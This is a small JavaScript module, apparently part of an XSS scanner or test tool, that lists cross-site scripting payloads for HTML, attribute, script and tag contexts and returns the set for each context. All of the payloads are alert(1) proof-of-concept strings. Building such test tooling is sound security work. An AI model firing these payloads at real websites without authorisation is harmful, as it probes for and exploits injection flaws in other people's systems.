const payloads = {
  html: [
    '<script>alert(1)</script>',
    '"><img src=x onerror=alert(1)>',
    '<svg onload=alert(1)>',
  ],
  attribute: [
    '"><img src=x onerror=alert(1)>',
    '" onmouseover="alert(1)',
    "'><svg onload=alert(1)>",
  ],
  script: [
    '};alert(1)//',
    '";alert(1)//',
    "';alert(1)//",
    '${alert(1)}',
  ],
  tag: [
    '><script>alert(1)</script>',
    '><img src=x onerror=alert(1)>',
  ],
};

export function payloadsFor(context) {
  return payloads[context] || payloads.html;
}
